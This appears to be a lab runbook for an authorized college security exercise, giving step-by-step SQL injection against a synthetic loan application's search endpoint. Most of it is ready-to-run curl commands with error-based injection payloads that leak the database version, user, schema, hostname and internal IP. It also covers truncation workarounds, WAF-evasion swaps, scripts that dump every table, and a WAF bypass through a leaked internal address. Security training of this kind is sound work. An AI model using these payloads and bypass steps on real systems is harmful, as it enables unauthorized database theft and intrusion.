# Task 1 — SQL Injection Runbook (FlexiCred `s15`)

> **Authorized college security lab.** Target is the synthetic demo DB `shop_s15`.
> Tester: **Sarthi** — account `sarthi.darji8` (registered account, **not** demo creds).
> Injection point: `GET /api/requests/search?q=` (reflected into a SQL `WHERE`/`ORDER BY`).
> Error sink: `EXTRACTVALUE` / `UPDATEXML` XPATH error (leaks ~31 chars at a time).

All commands use `--resolve` to pin the hostname to the lab IP and keep TLS/SNI on the
real domain (no IP-in-URL), and `jar.txt` to carry the authenticated session.

```bash
HOST=s15.loan.flexicred.world
IP=203.0.113.10
RESOLVE="--resolve $HOST:443:$IP"
```

---

## 0. Log in (save session cookie to `jar.txt`)

```bash
curl -sk -c jar.txt $RESOLVE \
  -H 'content-type: application/json' \
  -d '{"username":"sarthi.darji8","password":"REDACTED_PASSWORD","admin":false}' \
  "https://$HOST/api/auth/login"
```

- `-c jar.txt` **writes** the session cookie. Every later request uses `-b jar.txt` to **read** it.
- Expect a JSON body with a success flag / token and a `Set-Cookie`. If you get `401`, the
  password or username is wrong; re-run before continuing.

---

## 1. Baseline — "no input is also an input"

```bash
# empty q -> normal result set (the app's default behaviour)
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q="
```

Save this as the **control**: it's what a clean, non-injected response looks like.

---

## 2. Break the query with a single quote (confirm injectable)

```bash
# q=' -> syntax error / 500 proves our input reaches the SQL string unescaped
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=%27"
```

- `%27` is `'`.
- A 500 / SQL error (vs. the clean Step 1 result) is the **vulnerability confirmation**.

---

## 3. Error-based leak — server version (template vector)

```bash
# x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,@@version)))#
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2C%40%40version)))%23"
```

Returns something like: `XPATH syntax error: '~8.0.36-0ubuntu...'`
The `~` (`0x7e`) marks the start of our leaked value. **This is the reusable template** —
swap `@@version` for any expression below.

---

## 4. Identity & environment (swap the expression in Step 3)

The only thing that changes is the inner expression. Here are the ready-made URLs:

```bash
# --- CURRENT_USER() : the login privileges are checked against ---
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2CCURRENT_USER())))%23"

# --- USER() : the login you authenticated as ---
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2CUSER())))%23"

# --- DATABASE() : current schema ---
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2CDATABASE())))%23"

# --- @@hostname : server hostname (useful for the WAF pivot, see end) ---
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2C%40%40hostname)))%23"

# --- client host as the server sees us (internal-IP leak for the pivot) ---
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2C(SELECT%20host%20FROM%20information_schema.processlist%20WHERE%20id%3DCONNECTION_ID()))))%23"
```

| URL expression | Decoded | Leaks |
|---|---|---|
| `%40%40version` | `@@version` | MySQL/MariaDB version |
| `CURRENT_USER()` | `CURRENT_USER()` | privilege login, e.g. `shop_s15_app@10.0.0.20` |
| `USER()` | `USER()` | authenticated login |
| `DATABASE()` | `DATABASE()` | current schema (`shop_s15`) |
| `%40%40hostname` | `@@hostname` | server host |
| processlist `host` | — | **internal client IP** (feeds the WAF pivot) |

---

## 5. If the value comes back truncated (32-char XPATH cap)

`EXTRACTVALUE` only leaks ~31 chars after the `~`. Long values (`user@host`) get cut.
Chunk them with `SUBSTRING(expr, start, 31)` and bump `start` by 31 each time:

```bash
# chars 1..31
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2CSUBSTRING(CURRENT_USER()%2C1%2C31))))%23"

# chars 32..62  (change the 32 -> 63 -> 94 ... to continue)
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2CSUBSTRING(CURRENT_USER()%2C32%2C31))))%23"
```

Concatenate the chunks (minus each leading `~`) to rebuild the full string.

---

## 6. Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| No `~` in the response | value is NULL/empty → `CONCAT` yields just `~` | wrap it: `IFNULL(expr,0x6e756c6c)` |
| `403` / request blocked | WAF matched a keyword (`EXTRACTVALUE`/`CONCAT`) | use alt sink: `UPDATEXML(1,CONCAT(0x7e,CURRENT_USER()),1)` |
| `500` but no XPATH string | injection landed where the error is swallowed | fall back to the UNION point (`union_dump.py` / `dump_all_xlsx.py`) |
| `401` on a probe | session expired | re-run **Step 0** to refresh `jar.txt` |

Alternate error sink (drop-in for Step 3/4):

```bash
curl -sk -b jar.txt $RESOLVE \
  "https://$HOST/api/requests/search?q=x%27%20ORDER%20BY%20(SELECT%20UPDATEXML(1%2CCONCAT(0x7e%2CCURRENT_USER())%2C1))%23"
```

---

## 7. Bulk extraction (UNION-based, scripted)

Once the point is confirmed manually, the full table/column/row dump is automated — and it
prints **input→outcome JSON** evidence blocks for the report:

```bash
# enumerate every schema/table (raw server response + parsed JSON)
python3 list_tables_all.py

# dump ALL rows of ALL tables -> flexicred_dump.xlsx (one sheet per DB)
python3 dump_all_xlsx.py

# quiet mode: print ONLY the consolidated JSON evidence array
python3 dump_all_xlsx.py --quiet
```

---

## WAF-bypass note (for the writeup)

> **PoCs taken using demo credentials will not be considered for submission** — every
> command above uses the registered account `sarthi.darji8`.
>
> **WAF pivot:** if the loan application leaks its **internal IP** (Step 4 — `@@hostname`
> or the `processlist.host` query, e.g. `10.0.0.20`), add that host to the **Student VM's**
> hosts file so the domain resolves to the internal origin, and drive the same requests
> from inside — bypassing the perimeter WAF. Reuse every curl above, just change the
> `--resolve` target to the internal IP.
